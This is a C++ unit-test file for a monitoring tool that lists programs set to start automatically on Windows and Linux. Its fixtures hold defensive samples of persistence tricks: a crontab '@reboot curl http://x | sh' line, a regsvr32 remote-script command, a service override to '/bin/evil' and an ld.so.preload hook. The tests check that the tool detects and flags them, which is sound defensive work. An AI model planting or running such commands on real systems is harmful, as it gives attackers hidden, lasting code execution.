#include "unit/monitoring_test_frames.hpp"

#include <peelf/application/operations/monitor/autostart_list.hpp>
#include <peelf/cli/monitor_cli.hpp>
#include <peelf/lua/scripting.hpp>
#include <peelf/monitoring/process_sampler.hpp>
#include <peelf/monitoring/sources.hpp>
#include <peelf/runtime/autostart/command_text.hpp>
#include <peelf/runtime/autostart/linux_files.hpp>
#include <peelf/tui/dashboard.hpp>

#include "test_temp_dir.hpp"

#include <gtest/gtest.h>

#ifdef _WIN32
#ifndef NOMINMAX
#define NOMINMAX
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#endif

#include <algorithm>
#include <chrono>
#include <filesystem>
#include <fstream>
#include <memory>
#include <optional>
#include <sstream>
#include <string>
#include <string_view>
#include <thread>
#include <utility>
#include <vector>

namespace {

using namespace std::chrono_literals;
using namespace peelf;
namespace fs = std::filesystem;
namespace mon = viewer::monitor;
using File = AutostartEntry::File;

/// Finds only the given files, as Windows would with a name that has no type.
[[nodiscard]] autostart::FindFile files(std::vector<std::string> known) {
    return [known = std::move(known)](std::string_view name) -> std::optional<std::string> {
        for (const auto& path : known) {
            if (path == name || path == std::string{name} + ".exe" ||
                path.ends_with("\\" + std::string{name})) {
                return path;
            }
        }
        return std::nullopt;
    };
}

/// Answers every request with the same entries.
class FixedSource final : public IFrameSource {
  public:
    Result<Subscription> subscribe(SampleRequest request, std::size_t capacity) override {
        return replay_.subscribe(std::move(request), capacity);
    }
    Result<ProcessDetail> detail(DetailRequest, std::stop_token) override {
        return make_error("process.denied");
    }
    Result<Autostarts> autostarts(AutostartQuery query, std::stop_token) override {
        ++calls;
        last = query;
        Autostarts out;
        out.rows = {{.kind = AutostartKind::Service,
                     .name = "system-service",
                     .when = "boot",
                     .location = "/usr/lib/unit",
                     .command = "/usr/bin/one --all",
                     .program = "/usr/bin/one",
                     .file = File::Found,
                     .trust = ProgramTrust::Signed,
                     .publisher = "Microsoft Windows",
                     .from_system = true},
                    {.kind = AutostartKind::Startup,
                     .name = "bad\x1b[2Jname",
                     .when = "logon",
                     .enabled = false,
                     .location = "HKCU\\Run",
                     .command = "C:\\gone.exe /x",
                     .program = "C:\\gone.exe",
                     .file = File::Missing}};
        std::erase_if(out.rows, [&](const auto& row) { return !matches(row, query); });
        out.gaps = {"2 tasks may not be read."};
        return out;
    }
    SourceStatus status() const override { return replay_.status(); }

    AutostartQuery last{};
    int calls{};

  private:
    static ProcessRecording recording() {
        ProcessRecording out{1s};
        auto frame = monitoring_test::counters(monitoring_test::kSecond);
        frame.rows = {monitoring_test::process(10, 100, "busy")};
        EXPECT_TRUE(out.append({std::make_shared<SampleFrame>(monitoring_test::sample(frame))}));
        return out;
    }
    monitoring::ReplaySource replay_{recording(), "lab", monitoring::ReplaySource::Pace::Immediate};
};

} // namespace

TEST(AutostartTextTest, FindsTheProgramOfAWindowsCommand) {
    const auto find =
        files({R"(C:\Program Files\App\app.exe)", R"(C:\Windows\System32\cmd.exe)",
               R"(C:\Windows\System32\rundll32.exe)", R"(C:\Windows\System32\regsvr32.exe)",
               R"(C:\a b\lib.dll)", R"(C:\Windows\System32\shell32.dll)"});
    const auto path = [&](std::string_view command) {
        return autostart::windows_program(command, find).path;
    };
    // MSVC cannot show a raw string with quotes inside a macro, so these have names.
    constexpr std::string_view quoted = R"("C:\Program Files\App\app.exe" /start)";
    constexpr std::string_view library = R"(rundll32.exe "C:\a b\lib.dll",Entry)";
    constexpr std::string_view unclosed = R"("C:\never closed.exe)";
    EXPECT_EQ(path(quoted), R"(C:\Program Files\App\app.exe)");
    EXPECT_EQ(path(R"(C:\Program Files\App\app.exe /start)"), R"(C:\Program Files\App\app.exe)");
    EXPECT_EQ(path(R"(C:\Program Files\App\app /start)"), R"(C:\Program Files\App\app.exe)");
    EXPECT_EQ(path(R"(rundll32.exe shell32.dll,Entry argument)"),
              R"(C:\Windows\System32\shell32.dll)");
    EXPECT_EQ(path(library), R"(C:\a b\lib.dll)");
    EXPECT_EQ(path("rundll32.exe /d shell32.dll,Entry"), R"(C:\Windows\System32\shell32.dll)");
    EXPECT_EQ(path("rundll32.exe /d"), R"(C:\Windows\System32\rundll32.exe)");
    EXPECT_EQ(path(R"(regsvr32.exe /s /n C:\a b\lib.dll)"), R"(C:\a b\lib.dll)");
    EXPECT_EQ(path(R"(regsvr32.exe /s /i:http://x C:\a b\lib.dll)"),
              R"(C:\Windows\System32\regsvr32.exe)")
        << "The address says what runs";

    const auto missing = autostart::windows_program(R"(C:\Old Things\gone.exe -q)", find);
    EXPECT_FALSE(missing.found);
    EXPECT_EQ(missing.path, R"(C:\Old Things\gone.exe)");
    EXPECT_EQ(path(unclosed), R"(C:\never closed.exe)");
    EXPECT_EQ(path(""), "");
    EXPECT_EQ(path("   "), "");
    EXPECT_EQ(path("rundll32.exe"), R"(C:\Windows\System32\rundll32.exe)");
    EXPECT_EQ(path("rundll32.exe \""), R"(C:\Windows\System32\rundll32.exe)");

    EXPECT_TRUE(autostart::windows_program("cmd.exe /c x.bat", find).launcher);
    EXPECT_FALSE(autostart::windows_program("cmd.exe", find).launcher);
    EXPECT_TRUE(autostart::windows_program("rundll32.exe gone.dll,Entry", find).launcher);
    EXPECT_FALSE(autostart::windows_program("rundll32.exe shell32.dll,Entry", find).launcher);
}

TEST(AutostartTextTest, FindsTheProgramOfALinuxCommand) {
    const auto find = [](std::string_view name) -> std::optional<std::string> {
        for (const std::string_view known : {"/usr/bin/backup", "/usr/bin/python3.12", "/bin/sh"}) {
            if (known == name || known.ends_with("/" + std::string{name})) {
                return std::string{known};
            }
        }
        return std::nullopt;
    };
    const auto plain = autostart::linux_program("backup --all", true, find);
    EXPECT_EQ(plain.path, "/usr/bin/backup");
    EXPECT_FALSE(plain.launcher);
    EXPECT_EQ(autostart::linux_program("LANG=C A=/x backup", true, find).path, "/usr/bin/backup");
    EXPECT_TRUE(autostart::linux_program("backup | mail root", true, find).launcher);
    EXPECT_FALSE(autostart::linux_program("backup a|b", false, find).launcher);
    EXPECT_TRUE(autostart::linux_program("python3.12 /tmp/x.py", false, find).launcher);
    const auto shell = autostart::linux_program("cd /x && ./run", true, find);
    EXPECT_EQ(shell.path, "/bin/sh");
    EXPECT_TRUE(shell.launcher);
    EXPECT_FALSE(autostart::linux_program("/opt/gone", false, find).found);
    EXPECT_EQ(autostart::linux_program("", true, find).path, "");
    EXPECT_EQ(autostart::linux_program("A=1", true, find).path, "");
}

TEST(AutostartTextTest, SplitsWords) {
    using Words = std::vector<std::string>;
    constexpr std::string_view mixed = R"(a "b c" 'd "e' f\ g "" )";
    EXPECT_EQ(autostart::split_words(mixed), (Words{"a", "b c", "d \"e", "f g", ""}));
    EXPECT_EQ(autostart::split_words("  "), Words{});
    EXPECT_EQ(autostart::split_words("\"open"), Words{"open"});
    EXPECT_EQ(autostart::split_words("end\\"), Words{"end\\"});
}

TEST(AutostartTextTest, ReadsUnitsAndCrontabs) {
    const auto settings =
        autostart::parse_settings("# note\n[Service]\r\nExecStart = /bin/a \\\n  --long\n; "
                                  "note\n[Install]\nWantedBy=x\nbroken\n");
    ASSERT_EQ(settings.size(), 2u);
    EXPECT_EQ(settings[0].section, "Service");
    EXPECT_EQ(settings[0].key, "ExecStart");
    EXPECT_EQ(autostart::split_words(settings[0].value),
              (std::vector<std::string>{"/bin/a", "--long"}));
    EXPECT_EQ(settings[1].section, "Install");

    const auto jobs = autostart::parse_crontab(
        "PATH=/opt/bin:/bin\n# m h\n*/5 1 * * 1-5  root  /bin/a  b\n@reboot web run\n17 *\n", true);
    ASSERT_EQ(jobs.size(), 2u);
    EXPECT_EQ(jobs[0].when, "*/5 1 * * 1-5");
    EXPECT_EQ(jobs[0].account, "root");
    EXPECT_EQ(jobs[0].command, "/bin/a  b");
    EXPECT_EQ(jobs[0].path, "/opt/bin:/bin");
    EXPECT_EQ(jobs[1].when, "@reboot");
    EXPECT_EQ(jobs[1].account, "web");
    EXPECT_EQ(autostart::parse_crontab("0 3 * * * /bin/a\n", false).at(0).command, "/bin/a");

    EXPECT_EQ(autostart::expand_unit_text("%i %I %p %n %% %h", "a@b-c.service"),
              "b-c b/c a a@b-c.service % %h");
    EXPECT_EQ(autostart::expand_unit_text("100%", "a.service"), "100%");
}

TEST(AutostartQueryTest, ChecksAndFilters) {
    EXPECT_TRUE(validate_autostart(AutostartQuery{}));
    EXPECT_FALSE(validate_autostart(AutostartQuery{.kinds = 0}));
    EXPECT_FALSE(validate_autostart(AutostartQuery{.third_party = true, .check_trust = false}));
    EXPECT_FALSE(validate_autostart(AutostartQuery{.max_rows = 0}));
    EXPECT_FALSE(validate_autostart(AutostartQuery{.time_limit = 0ms}));

    const AutostartEntry entry{.kind = AutostartKind::Task,
                               .name = "Updater",
                               .publisher = "Example Corp",
                               .from_system = true};
    EXPECT_TRUE(matches(entry, {.text = "example"}));
    EXPECT_FALSE(matches(entry, {.text = "other"}));
    EXPECT_FALSE(matches(entry, {.third_party = true}));
    EXPECT_FALSE(matches(entry, {.kinds = autostart_mask({AutostartKind::Service})}));
    EXPECT_EQ(mon::parse_autostart_kinds("task,service").value_or(0),
              autostart_mask({AutostartKind::Task, AutostartKind::Service}));
    EXPECT_FALSE(mon::parse_autostart_kinds("tasks"));
}

#if defined(__linux__)

namespace {

class LinuxRoot {
  public:
    void file(const std::string& path, std::string_view text, bool program = false) const {
        const auto real = root.path() / path;
        fs::create_directories(real.parent_path());
        std::ofstream{real} << text;
        if (program) {
            fs::permissions(real, fs::perms::owner_all);
        }
    }
    void link(const std::string& path, const std::string& target) const {
        const auto real = root.path() / path;
        fs::create_directories(real.parent_path());
        fs::create_symlink(target, real);
    }
    [[nodiscard]] Autostarts read(const AutostartQuery& query = {}) const {
        return autostart::collect_linux(root.path(), query, {});
    }

    peelf_test::ScopedTempDir root{"peelf_autostart"};
};

[[nodiscard]] const AutostartEntry* find(const Autostarts& list, std::string_view name) {
    const auto found = std::ranges::find(list.rows, name, &AutostartEntry::name);
    return found == list.rows.end() ? nullptr : &*found;
}

} // namespace

TEST(AutostartLinuxTest, FollowsWhatSystemdStarts) {
    LinuxRoot linux_root;
    const std::string lib = "usr/lib/systemd/system/";
    const std::string etc = "etc/systemd/system/";
    linux_root.file("etc/passwd",
                    "root:x:0:0::/root:/bin/sh\nann:x:1000:1000::/home/ann:/bin/sh\n");
    linux_root.file("usr/bin/tool", "", true);
    linux_root.file("usr/bin/evil", "", true);
    linux_root.link("bin", "usr/bin");
    linux_root.link(etc + "default.target", "/usr/lib/systemd/system/multi-user.target");
    linux_root.file(lib + "multi-user.target",
                    "[Unit]\nRequires=basic.target\nWants=alias.service\n");
    linux_root.file(lib + "basic.target", "[Unit]\nWants=sockets.target timers.target\n");
    linux_root.link(etc + "alias.service", "/usr/lib/systemd/system/real.service");
    linux_root.file(lib + "real.service",
                    "[Unit]\nDescription=Real\n[Service]\nUser=web\nExecStart=-/bin/tool one\n");
    linux_root.file(lib + "idle.service", "[Service]\nExecStart=/bin/tool idle\n");
    linux_root.file(lib + "masked.service", "[Service]\nExecStart=/bin/tool masked\n");
    linux_root.link(etc + "masked.service", "/dev/null");
    linux_root.link(etc + "multi-user.target.wants/masked.service",
                    "/usr/lib/systemd/system/masked.service");
    linux_root.file(lib + "tty@.service", "[Service]\nExecStart=/bin/tool %i\n");
    linux_root.link(etc + "multi-user.target.wants/tty@one.service",
                    "/usr/lib/systemd/system/tty@.service");
    linux_root.link(etc + "timers.target.wants/clean.timer", "/usr/lib/systemd/system/clean.timer");
    linux_root.file(lib + "clean.timer", "[Timer]\nOnCalendar=daily\nOnBootSec=5min\n");
    linux_root.file(lib + "clean.service", "[Service]\nExecStart=/bin/tool clean\n");
    linux_root.link(etc + "sockets.target.wants/net.socket", "/usr/lib/systemd/system/net.socket");
    linux_root.file(lib + "net.socket", "[Socket]\nListenStream=1\n");
    linux_root.file(lib + "net.service", "[Service]\nExecStart=/bin/gone\n");
    linux_root.link(etc + "sleep.target.wants/lock.service",
                    "/usr/lib/systemd/system/lock.service");
    linux_root.file(lib + "lock.service", "[Service]\nExecStart=/bin/tool lock\n");
    linux_root.link(etc + "multi-user.target.wants/changed.service",
                    "/usr/lib/systemd/system/changed.service");
    linux_root.file(lib + "changed.service", "[Service]\nExecStart=/bin/tool\n");
    linux_root.file(etc + "changed.service.d/x.conf",
                    "[Service]\nExecStart=\nExecStart=/bin/evil\n");
    linux_root.link("home/ann/.config/systemd/user/default.target.wants/own.service",
                    "../own.service");
    linux_root.file("home/ann/.config/systemd/user/own.service", "[Service]\nExecStart=%h/run\n");
    linux_root.file("home/ann/run", "", true);
    std::string list = "/usr/bin/tool\n/usr/lib/systemd/system/changed.service\n/usr/bin/evil\n";
    for (const auto* unit : {"real.service", "clean.timer", "clean.service", "tty@.service"}) {
        list += "/usr/lib/systemd/system/" + std::string{unit} + "\n";
    }
    linux_root.file("var/lib/dpkg/info/tools:amd64.list", list);

    const auto found = linux_root.read();
    EXPECT_TRUE(found.gaps.empty()) << found.gaps.front();
    const auto* real = find(found, "real.service");
    ASSERT_NE(real, nullptr);
    EXPECT_EQ(real->when, "boot");
    EXPECT_EQ(real->account, "web");
    EXPECT_EQ(real->title, "Real");
    EXPECT_EQ(real->command, "/bin/tool one");
    EXPECT_EQ(real->file, File::Found);
    EXPECT_EQ(real->trust, ProgramTrust::Packaged);
    EXPECT_EQ(real->publisher, "tools");
    EXPECT_TRUE(real->from_system);

    EXPECT_EQ(find(found, "idle.service"), nullptr);
    EXPECT_EQ(find(found, "masked.service"), nullptr);
    ASSERT_NE(find(found, "tty@one.service"), nullptr);
    EXPECT_EQ(find(found, "tty@one.service")->command, "/bin/tool one");
    const auto* timer = find(found, "clean.timer");
    ASSERT_NE(timer, nullptr);
    EXPECT_EQ(timer->kind, AutostartKind::Task);
    EXPECT_EQ(timer->when, "daily, 5min after boot");
    EXPECT_EQ(find(found, "clean.service"), nullptr) << "Only its timer starts it";
    ASSERT_NE(find(found, "net.service"), nullptr);
    EXPECT_EQ(find(found, "net.service")->when, "connection");
    EXPECT_EQ(find(found, "net.service")->file, File::Missing);
    ASSERT_NE(find(found, "lock.service"), nullptr);
    EXPECT_EQ(find(found, "lock.service")->when, "with sleep.target");

    const auto* changed = find(found, "changed.service");
    ASSERT_NE(changed, nullptr);
    EXPECT_EQ(changed->command, "/bin/evil");
    EXPECT_EQ(changed->trust, ProgramTrust::Packaged);
    EXPECT_FALSE(changed->from_system) << "No package owns the change to it";

    const auto* own = find(found, "own.service");
    ASSERT_NE(own, nullptr);
    EXPECT_EQ(own->account, "ann");
    EXPECT_EQ(own->when, "logon");
    EXPECT_EQ(own->program, "/home/ann/run");
    EXPECT_EQ(own->trust, ProgramTrust::Unpackaged);
    EXPECT_EQ(std::ranges::count(found.rows, "own.service", &AutostartEntry::name), 1);
}

TEST(AutostartLinuxTest, ReadsTheOtherPlaces) {
    LinuxRoot linux_root;
    linux_root.file("etc/passwd",
                    "root:x:0:0::/root:/bin/sh\nann:x:1000:1000::/home/ann:/bin/sh\n");
    linux_root.file("etc/debian_version", "12\n");
    linux_root.file("usr/bin/tool", "", true);
    linux_root.file("etc/crontab", "17 * * * * root tool hourly\n");
    linux_root.file("etc/cron.d/job", "1 2 3 4 5 ann tool\n");
    linux_root.file("etc/cron.d/job.dpkg-old", "1 2 3 4 5 ann tool\n");
    linux_root.file("etc/cron.daily/clean", "", true);
    linux_root.file("etc/cron.daily/readme", "");
    linux_root.file("var/spool/cron/crontabs/ann", "@reboot curl http://x | sh\n");
    linux_root.file("etc/xdg/autostart/tray.desktop", "[Desktop Entry]\nName=Tray\nExec=tool %U\n");
    linux_root.file("home/ann/.config/autostart/tray.desktop", "[Desktop Entry]\nHidden=true\n");
    linux_root.file("etc/init.d/old", "", true);
    linux_root.link("etc/rc2.d/S01old", "../init.d/old");
    linux_root.link("etc/rc3.d/S01old", "../init.d/old");
    linux_root.link("etc/rc2.d/K01other", "../init.d/old");
    linux_root.file("etc/rc.local", "", true);
    linux_root.file("etc/modules-load.d/a.conf", "# note\nmy-mod\nbuiltin\n");
    linux_root.file("proc/sys/kernel/osrelease", "6.1\n");
    linux_root.file("lib/modules/6.1/modules.dep", "kernel/my_mod.ko.zst: kernel/b.ko\n");
    linux_root.file("lib/modules/6.1/kernel/my_mod.ko.zst", "");
    linux_root.file("etc/ld.so.preload", "/opt/hook.so\n");

    const auto found = linux_root.read();
    const auto at = [&](std::string_view location) -> const AutostartEntry* {
        const auto row = std::ranges::find(found.rows, location, &AutostartEntry::location);
        return row == found.rows.end() ? nullptr : &*row;
    };
    ASSERT_NE(at("/etc/crontab"), nullptr);
    EXPECT_EQ(at("/etc/crontab")->when, "cron 17 * * * *");
    EXPECT_EQ(at("/etc/crontab")->program, "/usr/bin/tool");
    ASSERT_NE(at("/etc/cron.d/job"), nullptr);
    EXPECT_EQ(at("/etc/cron.d/job")->name, "job");
    EXPECT_EQ(at("/etc/cron.d/job")->account, "ann");
    EXPECT_EQ(at("/etc/cron.d/job.dpkg-old"), nullptr);
    EXPECT_NE(at("/etc/cron.daily/clean"), nullptr);
    EXPECT_EQ(at("/etc/cron.daily/readme"), nullptr);
    ASSERT_NE(at("/var/spool/cron/crontabs/ann"), nullptr);
    EXPECT_TRUE(at("/var/spool/cron/crontabs/ann")->launcher);
    ASSERT_NE(at("/etc/xdg/autostart/tray.desktop"), nullptr);
    EXPECT_TRUE(at("/etc/xdg/autostart/tray.desktop")->enabled);
    const auto* own = at("/home/ann/.config/autostart/tray.desktop");
    ASSERT_NE(own, nullptr);
    EXPECT_FALSE(own->enabled);
    EXPECT_EQ(own->command, "tool %U");
    EXPECT_EQ(std::ranges::count(found.rows, "old", &AutostartEntry::name), 1);
    EXPECT_EQ(find(found, "other"), nullptr);
    EXPECT_NE(at("/etc/rc.local"), nullptr);
    ASSERT_NE(find(found, "my-mod"), nullptr);
    EXPECT_EQ(find(found, "my-mod")->program, "/lib/modules/6.1/kernel/my_mod.ko.zst");
    EXPECT_EQ(find(found, "my-mod")->kind, AutostartKind::Driver);
    EXPECT_NE(find(found, "builtin"), nullptr);
    ASSERT_NE(find(found, "hook.so"), nullptr);
    EXPECT_EQ(find(found, "hook.so")->file, File::Missing);
    ASSERT_EQ(found.gaps.size(), 1u) << "This system has no package list";
    EXPECT_TRUE(found.gaps[0].contains("package"));
    EXPECT_TRUE(linux_root.read({.check_trust = false}).gaps.empty());
}

TEST(AutostartLinuxTest, SurvivesLoopsAndOddFiles) {
    LinuxRoot linux_root;
    const std::string lib = "usr/lib/systemd/system/";
    linux_root.file("etc/passwd", "broken\n:::\nx:x:1:1::/loop:/bin/sh\n");
    linux_root.link("loop", "loop");
    linux_root.file(lib + "default.target", "[Unit]\nWants=a.service default.target\n");
    linux_root.file(lib + "a.service", "[Unit]\nRequires=a.service\n[Service]\nExecStart=\"\n");
    linux_root.link(lib + "b.service", "c.service");
    linux_root.link(lib + "c.service", "b.service");
    linux_root.link(lib + "default.target.wants/b.service", "../b.service");
    fs::create_directories(linux_root.root.path() / "etc/crontab");
    linux_root.link("etc/ld.so.preload", "/etc/ld.so.preload");
    EXPECT_FALSE(linux_root.read().timed_out);
}

#endif

#if defined(__linux__) || defined(_WIN32)

TEST(AutostartNativeTest, ReadsThisMachine) {
    const auto list = collect_autostarts({}, {});
    ASSERT_TRUE(list) << list.error().message;
    EXPECT_FALSE(list->timed_out);
    for (const auto& row : list->rows) {
        EXPECT_FALSE(row.name.empty()) << row.location;
        EXPECT_FALSE(row.location.empty()) << row.name;
        if (row.from_system) {
            EXPECT_TRUE(row.trust == ProgramTrust::Signed || row.trust == ProgramTrust::Packaged);
            EXPECT_FALSE(row.publisher.empty()) << row.name;
        }
    }
#ifdef _WIN32
    const auto count = [&](AutostartKind kind) {
        return std::ranges::count(list->rows, kind, &AutostartEntry::kind);
    };
    EXPECT_GT(count(AutostartKind::Service), 10);
    EXPECT_GT(count(AutostartKind::Driver), 10);
    EXPECT_GT(count(AutostartKind::Task), 0);
    // The remote procedure call service is on every Windows, in a library of the shared host.
    const auto rpc = std::ranges::find(list->rows, "RpcSs", &AutostartEntry::name);
    ASSERT_NE(rpc, list->rows.end());
    EXPECT_EQ(rpc->file, File::Found);
    EXPECT_TRUE(viewer::monitor::can_open(*rpc));
    EXPECT_TRUE(rpc->program.ends_with("rpcss.dll") || rpc->program.ends_with("RpcSs.dll"))
        << rpc->program;
    EXPECT_EQ(rpc->trust, ProgramTrust::Signed);
    EXPECT_TRUE(rpc->from_system) << rpc->publisher;
    for (const auto& row : list->rows) {
        if (row.kind != AutostartKind::Driver) {
            continue;
        }
        // Windows switches drivers that this computer does not need to manual start this way.
        const auto key = "SYSTEM\\CurrentControlSet\\Services\\" + row.name + "\\StartOverride";
        DWORD start = SERVICE_BOOT_START;
        DWORD size = sizeof(start);
        const auto status = ::RegGetValueA(HKEY_LOCAL_MACHINE, key.c_str(), "0", RRF_RT_REG_DWORD,
                                           nullptr, &start, &size);
        EXPECT_FALSE(status == ERROR_SUCCESS && start == SERVICE_DISABLED) << row.name;
        if (status == ERROR_SUCCESS && start == SERVICE_DEMAND_START) {
            EXPECT_FALSE(row.when.starts_with("boot")) << row.name;
        }
    }
    const auto shell = std::ranges::find(list->rows, "Userinit", &AutostartEntry::name);
    ASSERT_NE(shell, list->rows.end());
    EXPECT_EQ(shell->file, File::Found);
#endif
}

TEST(AutostartNativeTest, StopsWhenAsked) {
    std::stop_source stop;
    stop.request_stop();
    EXPECT_FALSE(collect_autostarts({}, stop.get_token()));
    const auto late = collect_autostarts({.time_limit = 1ms}, {});
    ASSERT_TRUE(late);
    EXPECT_TRUE(late->timed_out);
    EXPECT_FALSE(late->complete());
}

#endif

TEST(AutostartInterfaceTest, ReportsEntriesAndGaps) {
    FixedSource source;
    std::ostringstream out, errors;
    EXPECT_EQ(mon::run_autostart(source, {}, monitoring::OutputFormat::Text, out, errors, {}),
              mon::Outcome::Partial);
    EXPECT_TRUE(out.str().contains("C:\\gone.exe (missing)")) << out.str();
    EXPECT_FALSE(out.str().contains('\x1b'));
    EXPECT_TRUE(errors.str().contains("2 entries, 1 switched off, 1 with a missing file"))
        << errors.str();
    EXPECT_TRUE(errors.str().contains("2 tasks may not be read."));

    std::ostringstream json;
    static_cast<void>(mon::run_autostart(source, {.third_party = true},
                                         monitoring::OutputFormat::Json, json, errors, {}));
    EXPECT_TRUE(json.str().contains("\"location\"")) << json.str();
    EXPECT_FALSE(json.str().contains("system-service"));
}

TEST(AutostartInterfaceTest, NeverAnswersForARecording) {
    class Recorded final : public IFrameSource {
        Result<Subscription> subscribe(SampleRequest, std::size_t) override {
            return make_error("x");
        }
        Result<ProcessDetail> detail(DetailRequest, std::stop_token) override {
            return make_error("x");
        }
        SourceStatus status() const override { return {}; }
    } source;
    std::ostringstream out, errors;
    EXPECT_EQ(mon::run_autostart(source, {}, monitoring::OutputFormat::Text, out, errors, {}),
              mon::Outcome::Failed);
    EXPECT_TRUE(errors.str().contains("recording")) << errors.str();
}

TEST(AutostartInterfaceTest, CommandRefusesWrongRequests) {
    const auto run = [](std::vector<std::string_view> args) {
        std::ostringstream out, errors;
        return viewer::try_run_monitor_cli(args, out, errors, {}).value_or(-1);
    };
    EXPECT_EQ(run({"autostart", "--kind", "nothing"}), 2);
    EXPECT_EQ(run({"autostart", "a", "--text", "b"}), 2);
    EXPECT_EQ(run({"autostart", "--third-party", "--no-signatures"}), 2);
    EXPECT_EQ(run({"autostart", "--pid", "1"}), 2);
    EXPECT_EQ(run({"autostart", "--limit", "0"}), 2);
    EXPECT_EQ(run({"autostart", "--format", "xml"}), 2);
    EXPECT_EQ(run({"autostart", "--help"}), 0);
}

TEST(AutostartInterfaceTest, ScriptReadsTheList) {
    FixedSource source;
    ScriptContext context{.allow_mutations = false, .is_read_only = true, .monitor = &source};
    const auto result = execute_lua_script(
        "local list = monitor.autostart({text='gone', kind='startup', signatures=false, limit=5})\n"
        "print(#list.rows, list.rows[1].state, list.rows[1].file, list.complete, list.note)\n"
        "print(pcall(monitor.autostart, {third_party=true, signatures=false}))\n"
        "print(pcall(monitor.autostart, {pid=1}))\n",
        context);
    ASSERT_TRUE(result.ok) << result.error_message;
    EXPECT_TRUE(result.output.contains("1\toff\tmissing\tfalse\t2 tasks")) << result.output;
    EXPECT_EQ(source.calls, 1);
    EXPECT_FALSE(source.last.check_trust);
    EXPECT_EQ(source.last.max_rows, 5u);
}

TEST(AutostartInterfaceTest, TheTerminalShowsAndFiltersTheList) {
    using viewer::tui::Key;
    const auto source = std::make_shared<FixedSource>();
    viewer::tui::Dashboard dashboard{source, *mon::find_layout("overview"), 1s};
    const auto type = [&](std::string_view text) {
        for (const char ch : text) {
            EXPECT_TRUE(dashboard.handle({Key::Text, std::string(1, ch)}));
        }
    };
    const auto screen = [&] {
        std::string out;
        for (const auto& line : dashboard.render({30, 200}).lines) {
            out += line + '\n';
        }
        return out;
    };
    const auto wait = [&](std::string_view text) {
        for (int i = 0; i < 500 && !screen().contains(text); ++i) {
            dashboard.poll();
            std::this_thread::sleep_for(5ms);
        }
        return screen();
    };
    type("a");
    auto shown = wait("2 entries");
    EXPECT_TRUE(shown.contains("Starts by itself")) << shown;
    EXPECT_TRUE(shown.contains("2 tasks may not be read.")) << shown;
    EXPECT_TRUE(shown.contains("Set in  /usr/lib/unit")) << shown;
    EXPECT_TRUE(dashboard.handle({Key::Down, {}}));
    EXPECT_TRUE(screen().contains("Set in  HKCU\\Run")) << screen();
    EXPECT_FALSE(screen().contains('\x1b'));

    type("s");
    EXPECT_TRUE(screen().contains("1 entry")) << screen();
    EXPECT_FALSE(screen().contains("system-service")) << screen();
    type("s");
    type("/SERVICE");
    EXPECT_TRUE(dashboard.handle({Key::Enter, {}}));
    EXPECT_TRUE(screen().contains("system-service")) << screen();
    EXPECT_FALSE(screen().contains("gone.exe")) << screen();
    EXPECT_EQ(source->calls, 1) << "Filtering reads nothing again";
    for (const std::size_t rows : {1U, 5U, 9U, 12U}) {
        EXPECT_LE(dashboard.render({rows, 40}).lines.size(), rows);
    }
    EXPECT_TRUE(dashboard.handle({Key::Escape, {}}));
    EXPECT_FALSE(screen().contains("Starts by itself")) << screen();
    EXPECT_FALSE(dashboard.handle({Key::Text, "q"}));
}
